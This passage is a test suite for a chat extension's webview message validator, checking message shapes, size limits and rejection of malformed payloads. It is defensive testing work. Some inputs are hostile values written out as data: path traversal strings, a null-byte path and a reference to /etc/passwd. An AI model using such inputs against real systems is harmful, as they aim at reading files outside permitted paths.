        parseWebviewMessage({ type: 'files/drop-content', payload: { files: [], directory } })
      ).toBeNull();
    }
  });

  it('validates delegated image storage and release messages', () => {
    expect(
      parseWebviewMessage({
        type: 'images/store',
        payload: { id: 'image-1', name: 'image.png', content: 'YQ==', size: 1 },
      })
    ).toEqual({
      type: 'images/store',
      payload: { id: 'image-1', name: 'image.png', content: 'YQ==', size: 1 },
    });
    expect(
      parseWebviewMessage({
        type: 'images/release',
        payload: { paths: ['/tmp/image.png'], deferred: true, sessionId: 'session-1' },
      })
    ).toEqual({
      type: 'images/release',
      payload: { paths: ['/tmp/image.png'], deferred: true, sessionId: 'session-1' },
    });
    expect(
      parseWebviewMessage({
        type: 'images/store',
        payload: { id: 'image-1', name: 'image.png', content: 'YQ==', size: 2 },
      })
    ).toBeNull();
  });

  it('validates composer image persistence messages', () => {
    const message = {
      type: 'composer/images-update',
      payload: {
        images: [
          {
            id: 'image-1',
            url: 'data:image/png;base64,AA==',
            mime: 'image/png',
            filename: 'image.png',
            size: 1,
            contextFile: {
              path: '/tmp/varro/image.png',
              relativePath: 'image.png',
              type: 'file',
            },
          },
        ],
      },
    };

    expect(parseWebviewMessage(message)).toEqual(message);
    expect(
      parseWebviewMessage({
        type: 'composer/images-update',
        payload: { images: Array.from({ length: 6 }, () => message.payload.images[0]) },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'composer/images-update',
        payload: { images: [null] },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'composer/images-update',
        payload: {
          images: [
            {
              ...message.payload.images[0],
              contextFile: { path: '/tmp/image.png', relativePath: '', type: 'file' },
            },
          ],
        },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'composer/images-update',
        payload: {
          images: [
            {
              ...message.payload.images[0],
              contextFile: {
                path: '/tmp/image.png\0escape',
                relativePath: 'image.png',
                type: 'file',
              },
            },
          ],
        },
      })
    ).toBeNull();
  });

  it('accepts known message shapes from newer webview versions by ignoring extra fields', () => {
    expect(
      parseWebviewMessage({
        type: 'ready',
        version: '999',
        payload: { unsupported: true },
      })
    ).toEqual({ type: 'ready' });

    expect(
      parseWebviewMessage({
        type: 'vscode/open',
        version: '2',
        payload: {
          path: '/repo/src/app.ts',
          line: 12,
          kind: 'file',
          view: 'diff',
          requestId: 19,
          column: 7,
          selection: { startLine: 12, endLine: 14 },
        },
      })
    ).toEqual({
      type: 'vscode/open',
      payload: {
        path: '/repo/src/app.ts',
        line: 12,
        kind: 'file',
        view: 'diff',
        requestId: 19,
      },
    });

    expect(
      parseWebviewMessage({
        type: 'vscode/open',
        payload: { path: '/repo/src/app.ts', view: 'editor' },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'vscode/open',
        payload: { path: '/repo/src/app.ts', requestId: 'bad' },
      })
    ).toBeNull();
  });

  it('parses a ready document identity and rejects malformed identities', () => {
    expect(parseWebviewMessage({ type: 'ready', payload: { documentId: 7 } })).toEqual({
      type: 'ready',
      payload: { documentId: 7 },
    });
    expect(parseWebviewMessage({ type: 'ready', payload: { documentId: '7' } })).toBeNull();
    expect(
      parseWebviewMessage({ type: 'ready', payload: { documentId: 7, instanceId: 'window-2' } })
    ).toEqual({ type: 'ready', payload: { documentId: 7, instanceId: 'window-2' } });
    for (const instanceId of ['', 7, null]) {
      expect(
        parseWebviewMessage({ type: 'ready', payload: { documentId: 7, instanceId } })
      ).toBeNull();
    }
  });

  it('rejects malformed URLs and unsafe path traversal in helper guards', () => {
    expect(isAllowedExternalUrl('not a url')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session/../message')).toBe(false);
    expect(isAllowedApiRequest('POST', '/mcp/%2F/connect')).toBe(false);
  });
});

describe('parseWebviewMessage protocol coverage', () => {
  const entries = Object.entries(VALID_WEBVIEW_MESSAGES) as Array<
    [WebviewMessage['type'], WebviewMessage]
  >;

  it('has a fixture for every accepted message type', () => {
    expect(entries.map(([type]) => type).toSorted()).toEqual(
      Object.keys(WEBVIEW_MESSAGE_TYPES).toSorted()
    );
  });

  for (const [type, message] of entries) {
    it(`accepts a well-formed ${type}`, () => {
      // Round-trips through a structured clone the way the real bridge does,
      // so a fixture cannot accidentally pass by object identity.
      expect(parseWebviewMessage(structuredClone(message))).toEqual(message);
    });
  }

  /**
   * Types whose payload is optional by design. Most also tolerate garbage,
   * but an invalid folder target must not fall back to the folder picker. Listing
   * them explicitly means a type cannot quietly join the set later.
   */
  const OPTIONAL_PAYLOAD_TYPES = new Set<WebviewMessage['type']>([
    'ready',
    'context/request',
    'providers/refresh',
    'providers/auth-changed',
    'terminal-selection/clear',
    'files/clear',
    'files/pick',
    'webview/reload',
    'vscode/open-folder',
    'vscode/show-output',
    'schedules/open',
    'chat/new-editor',
    'chat/new-window',
    'vscode/open-settings',
    'server/restart',
    'promptCache/sync',
  ]);
  const GARBAGE_PAYLOAD_TYPES = new Set<WebviewMessage['type']>(
    [...OPTIONAL_PAYLOAD_TYPES].filter((type) => type !== 'vscode/open-folder')
  );

  it('tolerates a garbage payload only for the types that opt into it', () => {
    const tolerant = Object.keys(WEBVIEW_MESSAGE_TYPES).filter((type) =>
      [null, 'string', 42, true, []].some(
        (payload) => parseWebviewMessage({ type, payload }) !== null
      )
    );
    expect(tolerant.toSorted()).toEqual([...GARBAGE_PAYLOAD_TYPES].toSorted());
  });

  for (const [type] of entries) {
    if (GARBAGE_PAYLOAD_TYPES.has(type)) continue;
    it(`rejects ${type} with a non-object payload`, () => {
      for (const payload of [null, 'string', 42, true, []]) {
        expect(parseWebviewMessage({ type, payload })).toBeNull();
      }
      if (OPTIONAL_PAYLOAD_TYPES.has(type)) expect(parseWebviewMessage({ type })).toEqual({ type });
      else expect(parseWebviewMessage({ type })).toBeNull();
    });
  }
});

describe('parseWebviewMessage rejection paths', () => {
  it('accepts only a boolean window-theme preference', () => {
    expect(
      parseWebviewMessage({ type: 'window-chat-theme/set-reversed', payload: { reversed: false } })
    ).toEqual({
      type: 'window-chat-theme/set-reversed',
      payload: { reversed: false },
    });
    expect(
      parseWebviewMessage({ type: 'window-chat-theme/set-reversed', payload: { reversed: 'true' } })
    ).toBeNull();
  });
  it('rejects files/drop with unusable or oversized path lists', () => {
    expect(parseWebviewMessage({ type: 'files/drop', payload: { paths: '/a.ts' } })).toBeNull();
    expect(
      parseWebviewMessage({ type: 'files/drop', payload: { paths: ['/a.ts', 7] } })
    ).toBeNull();
    expect(parseWebviewMessage({ type: 'files/drop', payload: { paths: [''] } })).toBeNull();
    expect(
      parseWebviewMessage({ type: 'files/drop', payload: { paths: ['a'.repeat(4097)] } })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'files/drop',
        payload: { paths: Array.from({ length: 101 }, (_, index) => `/f${String(index)}.ts`) },
      })
    ).toBeNull();
  });

  it('accepts files/drop at the path-count boundary', () => {
    const paths = Array.from({ length: 100 }, (_, index) => `/f${String(index)}.ts`);
    expect(parseWebviewMessage({ type: 'files/drop', payload: { paths } })).toEqual({
      type: 'files/drop',
      payload: { paths },
    });
  });

  it('rejects file/read and files/remove without a usable path', () => {
    for (const type of ['file/read', 'files/remove'] as const) {
      expect(parseWebviewMessage({ type, payload: {} })).toBeNull();
      expect(parseWebviewMessage({ type, payload: { path: '' } })).toBeNull();
      expect(parseWebviewMessage({ type, payload: { path: 12 } })).toBeNull();
      expect(parseWebviewMessage({ type, payload: { path: 'a'.repeat(4097) } })).toBeNull();
    }
  });

  it('keeps file/read and files/remove as distinct types', () => {
    expect(parseWebviewMessage({ type: 'file/read', payload: { path: '/a.ts' } })).toEqual({
      type: 'file/read',
      payload: { path: '/a.ts' },
    });
    expect(parseWebviewMessage({ type: 'files/remove', payload: { path: '/a.ts' } })).toEqual({
      type: 'files/remove',
      payload: { path: '/a.ts' },
    });
  });

  it('rejects pdfs/store whose declared size disagrees with its base64 content', () => {
    expect(
      parseWebviewMessage({
        type: 'pdfs/store',
        payload: { id: 'pdf-1', name: 'a.pdf', content: 'YQ==', size: 99 },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'pdfs/store',
        payload: { id: '', name: 'a.pdf', content: 'YQ==', size: 1 },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'pdfs/store',
        payload: { id: 'pdf-1', name: '', content: 'YQ==', size: 1 },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'pdfs/store',
        payload: { id: 'pdf-1', name: 'a.pdf', content: 'YQ==', size: 1.5 },
      })
    ).toBeNull();
  });

  it('rejects queued-messages/release without a positive integer lease', () => {
    const base = { itemId: 'queued-1', sessionId: 'session-1' };
    expect(parseWebviewMessage({ type: 'queued-messages/release', payload: base })).toBeNull();
    for (const lease of [0, -1, 1.5, '4', Number.NaN]) {
      expect(
        parseWebviewMessage({ type: 'queued-messages/release', payload: { ...base, lease } })
      ).toBeNull();
    }
    expect(
      parseWebviewMessage({
        type: 'queued-messages/release',
        payload: { itemId: '', sessionId: 'session-1', lease: 4 },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'queued-messages/release',
        payload: { itemId: 'queued-1', sessionId: '', lease: 4 },
      })
    ).toBeNull();
  });

  it('requires session-plan-state/update to carry at least one tracked field', () => {
    expect(
      parseWebviewMessage({
        type: 'session-plan-state/update',
        payload: { sessionId: 'session-1' },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'session-plan-state/update',
        payload: { sessionId: 'session-1', skippedAt: Number.POSITIVE_INFINITY },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'session-plan-state/update',
        payload: { sessionId: 'session-1', agent: '   ' },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'session-plan-state/update',
        payload: { sessionId: 'session-1', skippedAt: null },
      })
    ).toEqual({
      type: 'session-plan-state/update',
      payload: { sessionId: 'session-1', skippedAt: null },
    });
  });

  it('preserves bounded agent selection acknowledgements', () => {
    const message = {
      type: 'session-plan-state/update',
      payload: { sessionId: 'session-1', agent: 'build', selectionId: 'selection-4' },
    };
    expect(parseWebviewMessage(message)).toEqual(message);
    for (const selectionId of ['', 'x'.repeat(129), 4, null]) {
      expect(
        parseWebviewMessage({ ...message, payload: { ...message.payload, selectionId } })
      ).toBeNull();
    }
  });

  it('rejects invalid shared read timestamps', () => {
    for (const seenAt of [-1, NaN, Infinity, '100', null, undefined]) {
      expect(
        parseWebviewMessage({
          type: 'session-read-state/update',
          payload: { sessionId: 'chat', seenAt },
        })
      ).toBeNull();
    }
    expect(
      parseWebviewMessage({
        type: 'session-read-state/update',
        payload: { sessionId: '', seenAt: 100 },
      })
    ).toBeNull();
  });

  it('parses bounded session unread state updates', () => {
    expect(
      parseWebviewMessage({
        type: 'session-unread-state/update',
        payload: { sessionId: 'session-1', kind: 'completed', unread: true, markerAt: 123 },
      })
    ).toEqual({
      type: 'session-unread-state/update',
      payload: { sessionId: 'session-1', kind: 'completed', unread: true, markerAt: 123 },
    });
    expect(
      parseWebviewMessage({
        type: 'session-unread-state/update',
        payload: { sessionId: 'session-1', kind: 'unknown', unread: true },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'session-unread-state/update',
        payload: { sessionId: 'session-1', kind: 'plan-ready', unread: 'yes' },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'session-unread-state/update',
        payload: { sessionId: 'session-1', kind: 'completed', unread: true, markerAt: NaN },
      })
    ).toBeNull();
  });

  it('rejects log messages without a message or with an unknown level', () => {
    expect(parseWebviewMessage({ type: 'log', payload: { msg: '' } })).toBeNull();
    expect(parseWebviewMessage({ type: 'log', payload: { msg: 'hi', level: 'debug' } })).toBeNull();
    expect(parseWebviewMessage({ type: 'log', payload: { msg: 'hi' } })).toEqual({
      type: 'log',
      payload: { msg: 'hi' },
    });
  });

  it('drops payloads supplied for payload-free message types', () => {
    expect(parseWebviewMessage({ type: 'files/clear', payload: { path: '/etc/passwd' } })).toEqual({
      type: 'files/clear',
    });
    expect(parseWebviewMessage({ type: 'files/pick', payload: { anything: true } })).toEqual({
      type: 'files/pick',
    });
    expect(parseWebviewMessage({ type: 'context/request', payload: 42 })).toEqual({
      type: 'context/request',
    });
  });

  it('rejects model-preferences/migrate without an object payload', () => {
    expect(parseWebviewMessage({ type: 'model-preferences/migrate' })).toBeNull();
    expect(parseWebviewMessage({ type: 'model-preferences/migrate', payload: [] })).toBeNull();
  });

  it('bounds oversized legacy model preferences during migration', () => {
    const oversized = 'x'.repeat(4_097);
    const parsed = parseWebviewMessage({
      type: 'model-preferences/migrate',
      payload: {
        modelVariantSelections: { valid: 'high', oversized },
        providerOrder: ['openai', oversized],
        modelOrder: ['openai:gpt-5', oversized],
        hiddenProviders: ['openai', oversized],
        hiddenModels: Array.from({ length: 10_001 }, (_, index) => `provider/model-${index}`),
        addedModels: [],
        pinnedModels: [],
        modelDisplayNames: { valid: 'Valid', [oversized]: 'Invalid' },
      },
    });

    expect(parsed).toEqual({
      type: 'model-preferences/migrate',
      payload: expect.objectContaining({
        modelVariantSelections: { valid: 'high' },
        hiddenProviders: ['openai'],
        hiddenModels: expect.any(Array),
        modelDisplayNames: { valid: 'Valid' },
      }),
    });
    if (parsed?.type === 'model-preferences/migrate') {
      expect(parsed.payload.hiddenModels).toHaveLength(10_000);
    }
  });
});

it('accepts bounded prompt cache history samples and rejects malformed ones', () => {
  const sample = { providerID: 'openai', modelID: 'gpt-6.2-sol', at: 1, gapMs: 600_000, hit: true };
  const parse = (samples: unknown[], sessionId = 'ses_1') =>
    parseWebviewMessage({ type: 'promptCache/samples', payload: { sessionId, samples } });
  expect(parse([sample])).toEqual({
    type: 'promptCache/samples',
    payload: { sessionId: 'ses_1', samples: [sample] },
  });
  expect(parse([{ ...sample, gapMs: 0 }])).toBeNull();
  expect(parse([{ ...sample, hit: 'yes' }])).toBeNull();
  expect(parse([{ ...sample, providerID: '' }])).toBeNull();
  expect(parse([sample], '../etc')).toBeNull();
  expect(parse(Array.from({ length: MAX_PROMPT_CACHE_SAMPLES + 1 }, () => sample))).toBeNull();
});
